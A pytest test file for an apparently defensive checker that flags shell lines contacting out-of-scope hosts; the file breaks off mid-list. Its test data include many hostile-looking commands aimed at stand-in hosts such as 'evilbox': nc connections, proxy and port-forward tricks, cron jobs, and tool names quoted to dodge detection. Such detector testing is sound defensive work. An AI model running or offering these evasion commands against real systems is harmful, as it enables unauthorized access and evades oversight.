"""A tool's own options and arguments under the argument-level scope check: which words are host positions, what a
runner, a wrapper or a shell runs after its host, and what a pipe or a here-text hands on."""
import pytest
from fixtures.scope import assessed
from fixtures.scope_verdicts import box_check as _box_check
from fixtures.scope_verdicts import positions_check as _positions_check

from magi.exec.extract.tables import Reader
from magi.exec.scope import Verdict


def test_a_tools_flags_never_take_its_host_as_their_value():
    """The valueless flags are those the pod's binaries list. A consumed value that is a dotted name is still
    a destination."""
    sc = _box_check()
    for bad, host in (("curl -L evil.top", "evil.top"), ("curl -s -L evil.top", "evil.top"),
                      ("curl -sSLk evilbox.top/x", "evilbox.top"), ("curl -# -i evil.top", "evil.top"),
                      ("curl --no-location evilbox", "evilbox"), ("curl --no-insecure --no-fail evilbox/x", "evilbox"),
                      ("wget -E -k -p evil.top", "evil.top"), ("wget -nv -H evil.top", "evil.top"),
                      ("ssh -G evilbox", "evilbox"), ("ssh -Y -K -n evilbox", "evilbox"),
                      ("ssh -vp 2222 evilbox", "evilbox"), ("nc -N evilbox 80", "evilbox"), ("nc -C evilbox 25", "evilbox"),
                      ("nc -u -C evilbox 53", "evilbox"), ("sftp evilbox", "evilbox"), ("sftp u@evil.top", "evil.top"),
                      ("sftp -J evilbox 10.0.0.1", "evilbox"), ("mysql -u root -p -h evilbox", "evilbox"),
                      ("whois -h evil.top x", "evil.top"), ("ncat --proxy evil.top:8080 10.0.0.1 80", "evil.top"),
                      ("curl -x evilbox:3128 http://10.0.0.1/", "evilbox"),
                      ("curl -Q evil.top http://10.0.0.1/", "evil.top"),        # a consumed value: a dotted named host
                      ("curl --unknown-opt proxy.evil.top:3128 http://10.0.0.1/", "proxy.evil.top"),
                      ("nmap 10.0.0.1 evilbox", "evilbox"), ("nmap -oN out evilbox", "evilbox"),
                      ("nmap -sI zombie 10.0.0.1", "zombie"), ("socat - TCP:evil.top:80", "evil.top"),
                      ("socat - TCP:evilbox:80", "evilbox"), ("socat - PROXY:10.0.0.1:evilbox:80", "evilbox"),
                      ("dig @ns1.evil.top x.htb", "ns1.evil.top"),
                      ("ssh -o ProxyJump=evil.top 10.0.0.1", "evil.top"), ("ssh -oProxyJump=evilbox 10.0.0.1", "evilbox"),
                      ("ssh -o 'HostName evilbox' alias", "evilbox"),
                      ('ssh -o ProxyJump="evilbox" 10.0.0.1', "evilbox"),
                      ("scp -o ProxyJump=evil.top f 10.0.0.1:/x", "evil.top"),
                      ("scp -oHostName=evilbox f alias:/x", "evilbox"),
                      ("sftp -o ProxyJump=evilbox 10.0.0.1", "evilbox"), ("sftp -o 'HostName evil.top' alias", "evil.top"),
                      ("masscan -p80 evilbox", "evilbox"), ("masscan -p80,443 --rate 100 10.0.0.1 evilbox", "evilbox"),
                      ("ssh -o ProxyCommand='nc evilbox 22' 10.0.0.1", "evilbox")):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == host, (bad, v)
    for ok in ("curl -A agent -u admin http://10.0.0.1/", "curl -sko page.html http://10.0.0.1/",
               "curl -o out.txt -w '%{http_code}' http://10.0.0.1/", "ssh -i id_rsa -l admin 10.0.0.1",
               "nmap -sV -oA scan 10.0.0.1", "nc -zv 10.0.0.1 $p", "socat - TCP:10.0.0.1:80",
               "wget -q -O - http://10.0.0.1/"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={"p": ("80",)}) is None, ok


@pytest.mark.parametrize("line", [
    "ldapsearch -H ldaps://10.0.0.1 -b dc=corp '(a=b)' {}",                      # text
    "gettgtpkinit.py -dc-ip 10.0.0.1 CORP/u {}",                                # a file
    "hashcat -m 0 {} w.txt"])                                                   # a login or a hash
def test_an_operand_its_row_reads_as_no_host_names_an_address_written_in_full_alone(line):
    """Text, a file or a login still names a full address, CIDR or bracketed IPv6; a short, integer, octal or hex
    number in it is none. An operand that is a host reads them all."""
    sc = _box_check()
    for full, host in (("203.0.113.7", "203.0.113.7"), ("203.0.113.0/24", "203.0.113.0/24"),
                       ("[2001:db8::7]", "2001:db8::7")):
        v = sc.verdict(line.format(full), reader=Reader.EXEC, env={})
        assert v is not None and v.host == host, (full, v)
    for number in ("1.1", "5.1.0", "168430341", "0x0a0a0b05", "012.10.11"):
        assert sc.verdict(line.format(number), reader=Reader.EXEC, env={}) is None, number
        v = sc.verdict(f"nc {number} 80", reader=Reader.EXEC, env={})
        assert v is not None, number


def test_a_version_in_prose_after_a_tools_name_names_no_host():
    sc = _box_check()
    for ok in ("python3 -c '\"\"\"run certipy (certipy 5.1.0 is recent)\"\"\"'",
               "bash <<'EOF'\n# GET via chisel\nchisel SOCKS to 127.0.0.1:5000\nEOF"):
        assert sc.verdict(ok, reader=Reader.EXEC, env={}) is None, ok


def test_what_ssh_runs_after_its_host_and_a_shells_c_string_are_command_lines():
    """The arguments after ssh's host (also under sshpass, after ssh's options there) are the remote command, read
    from its first word like a command-shaped payload; a shell's `-c` string and `eval`'s arguments likewise."""
    sc = _box_check()
    for bad in ("ssh 10.0.0.1 'nc evilbox 80'", "sshpass -p pw ssh -o StrictHostKeyChecking=no u@10.0.0.1 'nc evilbox 80'",
                "ssh 10.0.0.1 -p 22 'curl -s evilbox/x'", "ssh 10.0.0.1 sudo nc evilbox 80",
                "bash -c 'nc evilbox 80'", "sh -lc 'curl evilbox'", 'eval "nc evilbox 80"',
                "ssh 10.0.0.1 \"bash -c 'nc evilbox 80'\""):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (bad, v)
    for ok in ("ssh 10.0.0.1 cat app.config", "ssh 10.0.0.1 'id; exit'", "bash -c 'echo ok'",
               "ssh u@10.0.0.1 'true; curl -s http://127.0.0.1/ --data-binary \"a \\\"b\\\" OR c\"'"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


def test_the_line_nxc_hands_its_target_is_read_as_ssh_reads_its_remote_command():
    """`cmd.exe` on the target runs the value of `-x`. No table holds nxc's other letters, so a cluster of
    short options gives no `-x`."""
    sc = _box_check()
    for bad, host in (("nxc smb 10.0.0.1 -u a -p b -x 'nc evilbox 80'", "evilbox"),
                      ("nxc smb 10.0.0.1 -u a -p b -x 'nc evil.top 80'", "evil.top"),
                      ("netexec smb 10.0.0.1 -u a -p b -x'ping evilbox'", "evilbox"),
                      ("nxc winrm 10.0.0.1 -k -x='nslookup x evilbox'", "evilbox"),
                      ("crackmapexec smb 10.0.0.1 -x'cmd /c nc evilbox 80'", "evilbox"),
                      ("proxychains -q nxc smb 10.0.0.1 -x 'nc evilbox 80'", "evilbox")):
        for kw in ({"reader": Reader.SCRIPT, "env": {}}, {"reader": Reader.TYPED, "env": {}}):
            v = sc.verdict(bad, **kw)
            assert v is not None and v.host == host, (bad, kw, v)
    for ok in ("nxc smb 10.0.0.1 -u a -p b -x 'whoami'", "nxc smb 10.0.0.1 -u a -p b -x 'ping -n 1 10.0.0.1'",
               "nxc smb 10.0.0.1 -u a -p b --exec-method smbexec -x whoami",
               "nxc smb 10.0.0.1 -u a -p'prefixnc evilbox 80'", "nxc smb 10.0.0.1 -u a -pxnc\\ evilbox\\ 80"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


def test_windows_start_runs_the_command_after_its_switches_and_its_title():
    """`/d` takes a path, and a quoted window title comes before the program (`start "" prog`)."""
    sc = _box_check()
    for bad in ("nxc smb 10.0.0.1 -u admin -p pass -x 'cmd /c start /b ping evilbox'",
                "nxc smb 10.0.0.1 -u admin -p pass -x 'cmd /c START /MIN /D C:/tmp ping evilbox'"):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (bad, v)
    for ok in ("nxc smb 10.0.0.1 -u admin -p pass -x 'cmd /c start /b whoami'",
               """nxc smb 10.0.0.1 -u admin -p pass -x 'cmd /c start "" notepad'"""):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


@pytest.mark.parametrize("nc", [
    'n""c', "n''c", "n\\c", "\\nc", '"n"c', "'n'c", 'n"c"', "n'c'", "n$'c'", "$'n'c", "$'nc'", "$'\\x6e\\x63'", '$"nc"',
    "nc''", '/usr/bin/n""c', "/usr/bin/n\\c"])
def test_a_tool_is_the_command_bash_runs_however_its_name_is_quoted(nc):
    """Quotes, backslashes, `$'…'` and `$"…"` in or around a tool's name, or after its path, change nothing."""
    sc = _box_check()
    lines = (f"{nc} evilbox 80", f"sudo -u root {nc} evilbox 80", f"x=1; {nc} evilbox 80", f"echo hi | {nc} evilbox 80",
             f"echo $({nc} evilbox 80)", f"x=`{nc} evilbox 80`", f"({nc} evilbox 80)", f"if true; then {nc} evilbox 80; fi",
             f"xargs {nc} evilbox 80")
    for line in lines:
        for kw in ({"reader": Reader.SCRIPT, "env": {}}, {"reader": Reader.EXEC, "env": {}}, {}):
            v = sc.verdict(line, **kw)
            assert v is not None and v.host == "evilbox", (line, kw, v)
    v = sc.verdict(f"H=evilbox; {nc} $H 80", reader=Reader.SCRIPT, env={})
    assert v is not None and v.host == "evilbox", v
    if "'" not in nc:                                    # the form stands inside single quotes as it is
        for line in (f"bash -c '{nc} evilbox 80'", f"curl -d 'x=;{nc} evilbox 80' http://10.0.0.1/"):
            v = sc.verdict(line, reader=Reader.SCRIPT, env={})
            assert v is not None and v.host == "evilbox", (line, v)
    for ok in (f"{nc} 10.0.0.1 80", f"sudo {nc} 10.0.0.1 80", f"H=10.0.0.1; {nc} $H 80"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


@pytest.mark.parametrize("line, host", [
    ('smbc""lient //fs01/c$', "fs01"), ("mo\\unt -t cifs //fs01/share /mnt", "fs01"), ("n'e't view //fs01", "fs01"),
    ('impacket-ps""exec acme/u:pw@dc01', "dc01"), ("'secrets'dump.py acme/u:pw@dc01", "dc01"),     # a target spec's tool
    ('s""sh -J dc02 u@10.0.0.1', "dc02"), ("cu\\rl -x evilbox:8080 http://10.0.0.1/", "evilbox"),  # a host option's
    ('s""cp f evilbox:/tmp/', "evilbox"), ("so''cat - TCP:evilbox:80", "evilbox"), ('d"i"g @evilbox a.b', "evilbox"),
    ("ne't'cat evilbox 80", "evilbox"),
    ('ho""st 10.0.0.1 ns1', "ns1"), ('su""do host 10.0.0.1 ns1', "ns1"), ("'s'udo host 10.0.0.1 ns1", "ns1"),
    ('"su"do -u root nslookup 10.0.0.1 ns1', "ns1"),                           # a lookup tool's server behind a wrapper
    ("""bash -c 'su""do cu""rl evilbox'""", "evilbox"), ('''bash -c "'s'udo curl evilbox"''', "evilbox"),
    ('''cu""rl -d "x=;nc evilbox 80" http://10.0.0.1/''', "evilbox"),          # the command whose argument holds a line
    ('''"curl" -d "x=;nc evilbox 80" http://10.0.0.1/''', "evilbox"),
    ('nm""ap -iR 5', "nmap -iR"), ("sudo mas\\scan -iR 10 -p80", "masscan -iR"), ("""bash -c "'n'map -iR 5\"""", "nmap -iR"),
])
def test_a_rule_keyed_by_a_commands_name_reads_the_word_bash_runs(line, host):
    v = _box_check().verdict(line, reader=Reader.SCRIPT, env={})
    assert v is not None and v.host == host, v


@pytest.mark.parametrize("line, host", [
    ('env F=ho""st host 10.0.0.1 evilbox', "evilbox"), ('F=ho""st host 10.0.0.1 evilbox', "evilbox"),
    ('su""do env F=ho""st host 10.0.0.1 evil.zzz', "evil.zzz"), ('env F=nsl""ookup nslookup 10.0.0.1 evilbox', "evilbox"),
    ('env F=n""c nc 10.0.0.1 80; nc evilbox 80', "evilbox"),
    ("env F=host host 10.0.0.1 evilbox", "evilbox"), ("F=nslookup G=nslookup nslookup 10.0.0.1 evilbox", "evilbox"),
])
def test_a_word_that_holds_a_tools_name_hides_no_argument_of_the_tool_named_after_it(line, host):
    """A tool's name in an assignment's value, plain or spelled by a quote, hides nothing the command named after it
    reads: its server and its host are refused as without that word, and no tool's name is read as a host."""
    sc = _box_check()
    for kw in ({"reader": Reader.SCRIPT, "env": {}}, {"reader": Reader.TYPED, "env": {}}, {}):
        v = sc.verdict(line, **kw)
        assert v is not None and v.host == host and {u.host for u in v.undeclared} == {host}, (kw, v)


def test_a_word_names_the_tool_bash_runs_for_it_and_one_that_only_holds_a_tools_name_names_none():
    """A quoted run with more glued on is read as the tool bash runs, the words after it its arguments (a tool's name
    among them too); a word that only holds a tool's name, a blank in it or a mention of it names no tool."""
    sc = _box_check()
    v = sc.verdict('"nc"at evilbox 80', reader=Reader.SCRIPT, env={})      # `ncat` to bash: its host alone
    assert v is not None and {u.host for u in v.undeclared} == {"evilbox"}, v
    v = sc.verdict('subprocess.run(["curl -o n\'\'c", "evil.zzz"])', reader=Reader.PROGRAM)
    assert v is not None and v.host == "evil.zzz", v            # the literals after it are still curl's arguments
    for ok in ('x"nc" evilbox 80', '"nc evilbox" 80', "nc\\ evilbox 80", 'echo n""c evilbox 80', 'grep "n"c evilbox.txt',
               '''"echo" -d "x=;nc evilbox 80"''', 'ho""st 10.0.0.1', 'tcpdump "ho"st 10.0.0.1 and port 80',
               'ho""st host 10.0.0.1 evil.zzz', 'sudo "h"ost host 10.0.0.1 evil.zzz'):     # `host` asks 10.0.0.1
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    # Known limit: a name that holds an expansion is no name the tables hold, and its host argument is not read
    for limit in ("X=nc; $X evilbox 80", "X=n; ${X}c evilbox 80", "$(echo nc) evilbox 80", "`echo nc` evilbox 80"):
        assert sc.verdict(limit, reader=Reader.SCRIPT, env={}) is None, limit


@pytest.mark.parametrize("wrapper", [
    "strace", "strace -f -e trace=network -o out.txt", "ltrace", "taskset -c 0", "taskset 1", "unshare", "unshare -rn",
    "nsenter -t 1 -m", "nsenter --", "proxychains", "proxychains4 -q -f pc.conf", "torsocks", "faketime +0",
    "chroot /", "sudo chroot --userspec=u:g /mnt", "docker exec c", "docker exec -it -u root c", "podman exec c",
    "kubectl exec p --", "kubectl -n ns exec -it p -c app --", "timeout $T", "timeout -s KILL $T", "nice -n 5 ionice -c 3",
    "xargs -n 1", "sshpass -p pw ssh 10.0.0.1", "tsocks", "torify", "socksify", "fakeroot -s s.save", "firejail --quiet",
    "chronic", "ts -L lab", "eatmydata", "chrt -f 10", "setarch x86_64 -R", "gosu u", "su-exec u",
    "numactl -N 0", "setpriv --reuid 1 --init-groups", "setpriv --euid 1000"])
def test_a_wrapper_the_tables_name_does_not_hide_the_line_its_command_runs(wrapper):
    """A wrapper execs the command it is given after its own options and operands."""
    sc = _box_check()
    for option in ('"-c"', "'-c'", '-"c"', "-c"):
        v = sc.verdict(f"{wrapper} sh {option} 'nc evilbox 80'", reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (wrapper, option, v)
        assert sc.verdict(f"{wrapper} sh {option} 'nc 10.0.0.1 80'", reader=Reader.SCRIPT, env={}) is None, (wrapper, option)


@pytest.mark.parametrize("action", ["nc {} 80", "sh -c 'nc {} 80'", "sudo xargs nc {} 80", "eval nc {} 80"])
def test_each_command_a_find_runs_is_read(action):
    """S4: a find runs the command of each of its actions, not of its first alone: a host any of them contacts is
    a destination of the line."""
    sc = _box_check()
    for line in (r"find /tmp -exec true \; -exec {} \;", r"find /tmp -exec true {{}} + -name x -ok {} \; -exec id \;"):
        v = sc.verdict(line.format(action.format("evilbox")), reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (line, v)
        assert sc.verdict(line.format(action.format("10.0.0.1")), reader=Reader.SCRIPT, env={}) is None, line


def test_what_a_lines_commands_run_is_found_in_work_bounded_by_the_text(monkeypatch):
    """Each nesting level costs work linear in the text; text nested deeper than the levels read is refused
    as untraceable."""
    from magi.exec.extract import walk
    lexed: list[str] = []
    lex = walk.split_text
    monkeypatch.setattr(walk, "split_text", lambda text: lexed.append(text) or lex(text))
    sc = _box_check()

    def verdict(line: str) -> Verdict | None:
        del lexed[:]
        return sc.verdict(line, reader=Reader.SCRIPT, env={})

    for chain, texts in (("'eval' " * 320 + "true", 1), ("'eval' " * 320 + "nc evilbox 80", 1),
                         ("'eval' " * 320 + "'nc evilbox 80'", 2),
                         ("sudo env timeout 5 " * 100 + "'eval' 'watch' " * 100 + "true", 1),
                         ("""'eval' "eval 'eval' 'eval' \\"nc evilbox 80\\"\"""", 3)):
        v = verdict(chain)
        assert len(lexed) == texts, (chain[:40], len(lexed))
        assert (v is not None and v.host == "evilbox") == ("evilbox" in chain), (chain[:40], v)
    v = verdict("$(" * 8 + "su '-c' 'nc evilbox 80'" + ")" * 8)
    assert v is not None and v.host == "evilbox" and len(lexed) == 10, (v, len(lexed))
    for deep in ("$(" * 2000 + "true" + ")" * 2000,
                 "".join(f"bash <<A{i}\n" for i in range(400)) + "true\n" + "".join(f"A{i}\n" for i in reversed(range(400)))):
        v = verdict(deep)
        assert len(lexed) == walk.DEPTH + 1, len(lexed)
    # a text many commands are fed is one text: the line, the held line and the fed text, each lexed once
    for fed in ("bash -c '" + "sh;" * 500 + "' <<< 'nc evilbox 80'",
                "sudo bash -c '" + "sh; python3; " * 200 + "' <<< 'nc evilbox 80'"):
        v = verdict(fed)
        assert v is not None and v.host == "evilbox" and len(lexed) == 3, (fed[:40], v, len(lexed))


def test_what_a_pipe_brings_a_shell_or_an_interpreter_is_not_read():
    """A line whose host stands only in the piped text passes, whether the producer spells or computes it."""
    sc = _box_check()
    for ok in ("echo 'nc 10.0.0.1 80' | bash", 'H=10.0.0.1; echo "nc $H 80" | sh', "echo 'id; uname -a' | sh",
               "curl -s http://10.0.0.1/install.sh | sh", "echo 'nc evilbox 80' | bash x.sh",
               "echo 'nc evilbox 80' | tee notes.txt", "echo 'nc evilbox 80' | grep nc",
               "echo 'nc evilbox 80' | ssh 10.0.0.1 cat", "echo 'nc evilbox 80'; bash x.sh"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    # What the producer computes is not what it was given: none of these hands the shell the host the line spells
    for computed in ("printf 'nc \\x62ox 80\\n' | sh", "echo -e 'nc \\x62ox 80' | sh", "echo 'nc \\x62ox 80' | sh",
                     "echo 'nc blocked 80' | sed s/blocked/box/ | sh", "printf 'nc %s 80\\n' evilbox | sh",
                     "echo 'nc evilbox 80' | base64 | base64 -d | sh", "echo 'nc evilbox 80' | tr a-z A-Z | sh"):
        assert sc.verdict(computed, reader=Reader.SCRIPT, env={}) is None, computed


def test_what_a_sender_finds_on_its_stdin_is_read_as_what_it_sends():
    """A here-doc or here-string fed to a sender goes to the far side; the chain's last command decides
    (`ssh h cat` runs nothing). A typed line scans a here-doc body as command text."""
    sc = _box_check()
    shell, typed = {"reader": Reader.SCRIPT, "env": {}}, {"reader": Reader.TYPED, "env": {}}
    for bad in ("ssh 10.0.0.1 <<EOF\nnc evilbox 80\nEOF",
                "evil-winrm -i 10.0.0.1 <<EOF\nnc evilbox 80\nEOF", "nc 10.0.0.1 80 <<EOF\nnc evilbox 80\nEOF",
                "curl -d @- http://10.0.0.1/ <<EOF\nnc evilbox 80\nEOF", "ssh 10.0.0.1 <<< 'nc evilbox 80'",
                "ssh 10.0.0.1 nc 10.0.0.1 80 <<'EOF'\nnc evilbox 80\nEOF"):
        for kw in (shell, typed) if "EOF" in bad else (shell,):
            v = sc.verdict(bad, **kw)
            assert v is not None and v.host == "evilbox", (bad, kw, v)
    for ok in ("echo 'nc evilbox 80' | ssh 10.0.0.1 cat", "ssh 10.0.0.1 <<EOF\nid\nEOF", "nc 10.0.0.1 80 < req.txt",
               "cat <<EOF > notes.txt\nnc evilbox 80\nEOF"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


def test_a_job_or_a_schedule_read_on_stdin_is_read_as_what_runs_later():
    """`at -f job.sh` and `crontab jobs` read a file, so their stdin is not read."""
    sc = _box_check()
    for bad in ("at now <<EOF\nnc evilbox 80\nEOF", "crontab - <<EOF\n* * * * * nc evilbox 80\nEOF",
                "crontab -u root <<< '* * * * * nc evilbox 80'"):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (bad, v)
    for ok in ("at now <<EOF\nid\nEOF", "crontab - <<EOF\n* * * * * id\nEOF", "at -f job.sh now <<EOF\nnc evilbox 80\nEOF",
               "crontab jobs <<EOF\n* * * * * nc evilbox 80\nEOF"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


def test_content_names_a_host_wherever_a_tools_name_stands_in_it():
    """Content (a config, a crontab) is read from each sender, runner, shell or interpreter name in it,
    comments too. A bash line runs no such text; a typed line reads its comments, since `#` may be text."""
    sc = _box_check()
    for text in ("Host jump\n  ProxyCommand nc evilbox 22\n", "* * * * * nc evilbox 80\n",
                 "[Service]\nExecStart=/bin/bash -c 'nc evilbox 4444'\n", "# ProxyCommand nc evilbox 22\n",
                 "ProxyCommand bash -c 'nc evilbox 22'", "see nc evilbox for details"):
        v = sc.verdict(text)
        assert v is not None and v.host == "evilbox", (text, v)
        assert sc.verdict(text, reader=Reader.SCRIPT, env={}) is None, text
    for ok in ("for p in ping nc; do echo $p; done", "case $x in nc) ping;; esac", "env F=nc nc 10.0.0.1 80",
               "x=host 10.0.0.1 evilbox", "echo host a b"):
        assert sc.verdict(ok) is None, ok
    for typed in ("true # see nc evilbox", "true # ; nc evilbox 80"):
        v = sc.verdict(typed, reader=Reader.TYPED, env={})
        assert v is not None and v.host == "evilbox", (typed, v)
        assert sc.verdict(typed, reader=Reader.SCRIPT, env={}) is None, typed


def test_a_line_typed_into_a_session_is_read_as_written():
    """Its reader may be no bash, so a tool's name anywhere names the host after it. `cmd` runs its operands
    only after `/c` or `/k`."""
    sc = _box_check()
    for line, host in (("echo nc evilbox 80", "evilbox"), ("echo nmap -iR 5", "nmap -iR"),
                       ('ho""st host 10.0.0.1 evil.zzz', "evil.zzz"),
                       ('echo "x=http://10.0.0.1;nc evilbox 80"', "evilbox")):
        v = sc.verdict(line, reader=Reader.TYPED, env={})
        assert v is not None and v.host == host, (line, v)
        assert sc.verdict(line, reader=Reader.SCRIPT, env={}) is None, line
    for line in ("cmd /c nc evilbox 80", 'cmd.exe /C "nc evilbox 80"', "cmd /q /k nc evilbox 80", "cmd /cnc evilbox 80"):
        v = sc.verdict(line, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (line, v)
    for kw in ({"reader": Reader.SCRIPT, "env": {}}, {"reader": Reader.TYPED, "env": {}}):
        assert sc.verdict('cmd = "sudo nc evilbox 80"', **kw) is None, kw


def test_a_typed_line_names_a_tool_in_any_case_and_a_windows_programs_file_by_its_name():
    """A Windows shell opened in the pane runs a name in any case."""
    sc = _box_check()
    for line in ("PING.EXE evilbox", "C:\\Windows\\System32\\PING.EXE evilbox", "NSLOOKUP x evilbox",
                 "nslookup.exe x evilbox", "Nc evilbox 80", 'curl -d "x=;PING.EXE evilbox" http://10.0.0.1/'):
        v = sc.verdict(line, reader=Reader.TYPED, env={})
        assert v is not None and v.host == "evilbox", (line, v)
    for line in ("PING.EXE 10.0.0.1", "NSLOOKUP x 10.0.0.1", "Pong.exe evilbox"):
        assert sc.verdict(line, reader=Reader.TYPED, env={}) is None, line


def test_a_compound_before_a_pipe_hands_on_the_files_each_command_inside_it_reads():
    """A command in a subshell, group, `if`, loop or `case` writes to the pipe after the close, unless
    redirected. A function's definition writes nothing there, and piped text is never read as a program."""
    from fixtures.walked import run_files
    sc = _box_check()
    for ok in ("(echo 'nc 10.0.0.1 80') | sh", "(echo 'nc evilbox 80' > f) | sh", "(echo 'nc evilbox 80') > f | sh",
               "{ echo 'nc evilbox 80'; } > /dev/null | sh", "(echo 'nc evilbox 80' >&2) | sh",
               "(echo 'nc evilbox 80') | grep nc", "(echo 'nc evilbox 80'; sh) | cat", "(echo 'nc evilbox 80'); sh x.sh",
               "f() { echo 'nc evilbox 80'; } | sh", "f() (echo 'nc evilbox 80') | sh",
               "(function f { :; echo 'nc evilbox 80'; }; true) | sh", "f()\n{ echo 'nc evilbox 80'; } | sh",
               "function f() (echo 'nc evilbox 80') | sh", "{ f() { echo 'nc evilbox 80'; }; } | sh",
               "(echo 'nc evilbox 80' 01>f) | sh"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    files = {
        "(cat x.sh) | sh": [("x.sh", "shell")], "{ cat x.sh; cat y.sh; } | bash -s": [("x.sh", "shell"), ("y.sh", "shell")],
        "if true; then cat x.sh; fi | sh": [("x.sh", "shell")], "for f in a b; do cat x.sh; done | sh": [("x.sh", "shell")],
        "( { cat x.sh; } ) | sudo sh": [("x.sh", "shell")], "(cat x.sh | sort) | sh": [("x.sh", "shell")],
        "(cat t.txt) | xargs -n1 nmap": [("t.txt", "all")], "(cd poc; cat x.sh) | sh": [("poc/x.sh", "shell")],
        "if [ -f x.sh ]; then cat x.sh; fi | sh": [("x.sh", "shell")],
        "while read l; do cat x.sh; done < names | sh": [("x.sh", "shell"), ("names", "shell")],
        "while read l; do nc $l 80 >/dev/null; cat x.sh; done < names | sh": [("names", "all"), ("names", "shell"),
                                                                                 ("x.sh", "shell")],
        "(cat x.sh > f) | sh": [], "(cat x.sh) > f | sh": [], "(cat x.sh) | grep x": [], "(cat x.sh; sh) | cat": [],
        "cat x.sh | gcc -E -P -xc - | sh": [("x.sh", "shell")],
        "cat x.sh | cc -E -P -x c - -o - | bash": [("c", "auto"), ("c", "shell"), ("x.sh", "shell")],
        'echo "$(sh)"; cat x.sh | >sink': [("x.sh", "shell")],
    }
    for line, want in files.items():
        assert run_files(line) == want, line


def test_a_variable_in_a_text_a_command_holds_is_read_where_that_command_runs():
    """A here-doc or here-string expands with the values held there; a later assignment is no value of it."""
    sc = _box_check()
    pad = "x" * 300
    for bad in (f'H=evilbox; sh <<EOF; H=10.0.0.1\n{pad}; nc $H 80\nEOF',):
        for kw in ({"reader": Reader.SCRIPT}, {"reader": Reader.TYPED}):
            v = sc.verdict(bad, env={}, **kw)
            assert v is not None and v.host == "evilbox", (bad[:40], bad[-40:], kw, v)
    for ok in ('H=evilbox; H=10.0.0.1; echo "id; uname -a; nc $H 80" | sh', f'H=10.0.0.1; echo "{pad}; nc $H 80" | sh',
               f'H=10.0.0.1; echo "{pad}; nc $H 80" | sh; H=10.0.0.1', f'echo "{pad}; nc 10.0.0.1 80" | sh; H=evilbox',
               f'H=evilbox; echo "{pad}; nc 10.0.0.1 80" | sh', f'H=10.0.0.1; bash -c "{pad}; nc $H 80"',
               f'H=10.0.0.1; echo "{pad}; nc $H 80" | sh; H=evilbox'):     # the value the word's offset reaches: none
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, (ok[:40], ok[-40:])


def test_random_targets_in_a_line_a_command_runs_are_refused_as_on_the_line_itself():
    sc = _box_check()
    for cmd, tool in (("bash -c 'nmap -iR 5'", "nmap -iR"), ("""bash "-c" 'nmap -sS -iR100 -p 80'""", "nmap -iR"),
                      ("su -c 'masscan --iR 5 -p80'", "masscan -iR"), ("ssh 10.0.0.1 'nmap -iR5'", "nmap -iR"),
                      ("bash <<< 'nmap -iR 5'", "nmap -iR"),
                      ("""bash -c "su -c 'nmap -iR 5'\"""", "nmap -iR")):
        v = sc.verdict(cmd, reader=Reader.SCRIPT, env={})
        assert v is not None and (v.host, v.kind) == (tool, "random"), cmd
        assert assessed(sc, cmd, reader=Reader.SCRIPT).contacts, cmd
    for ok in ("bash -c 'nmap -sV 10.0.0.1'", "bash -c 'nmap -iL hosts.txt'", "echo 'nmap -iR 5'",
               "grep -c 'nmap -iR' notes.txt", "echo 'nmap -iR 5' | tee notes.txt", "bash -c 'echo ok' -c 'nmap -iR 5'",
               "python3 -c 'print(1)' 'bash' '-c' 'nmap -iR 5'"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


@pytest.mark.parametrize(("command", "host"), [
    # curl --connect-to HOST1:PORT1:HOST2:PORT2: curl connects to HOST2
    ("curl --connect-to 10.10.11.5:80:evilbox:80 http://10.10.11.5/", "evilbox"),
    ("curl --connect-to=::evil.top: http://box.htb/", "evil.top"),
    ("curl --connect-to ::[2001:db8::1]:443 https://box.htb/", "2001:db8::1"),
    ("curl --connect-to ::10.10.11.5: http://box.htb/", None),
    ("curl --connect-to 10.10.11.5:80::8080 http://10.10.11.5/", None),         # HOST2 empty: the request's own host
    # ssh -L [bind_address:]port:host:hostport: the remote side connects to host
    ("ssh -L 8080:evilbox:80 10.10.11.5", "evilbox"),
    ("ssh -NL 127.0.0.1:8080:evil.top:80 10.10.11.5", "evil.top"),
    ("ssh -L8080:evilbox:80 10.10.11.5", "evilbox"),
    ("ssh -L 8080:10.10.11.5:80 10.10.11.5", None),
    ("ssh -L 8080:/run/app.sock 10.10.11.5", None),                              # a remote socket: no host
    # ssh -R [bind_address:]port:host:hostport: this side connects to host
    ("ssh -R 9000:evilbox:22 10.10.11.5", "evilbox"),
    ("ssh -R 0.0.0.0:9000:evil.top:22 10.10.11.5", "evil.top"),
    ("ssh -R 1080 10.10.11.5", None),                                           # a reverse SOCKS proxy: no host
    ("ssh -R 9000:/tmp/local.sock 10.10.11.5", None),
    # traceroute -g gateway / --gateway=gateway (a comma-separated list): the source route's gateways
    ("traceroute -g evilbox 10.10.11.5", "evilbox"),
    ("traceroute -gevilbox 10.10.11.5", "evilbox"),
    ("traceroute --gateway=10.10.11.5,evil.top 10.10.11.5", "evil.top"),
    ("traceroute -g 10.10.11.5 10.10.11.5", None),
    ("ssh -J 10.10.11.5,jumpb 10.10.11.5", "jumpb"),                            # every host option reads its list
    # nslookup [-option] [name | -] [server], host [-options] hostname [server]: the server it asks
    ("nslookup box.htb ns1.evil.top", "ns1.evil.top"),
    ("nslookup -type=mx box.htb ns1.evil.top", "ns1.evil.top"),
    ("nslookup - ns1.evil.top", "ns1.evil.top"),
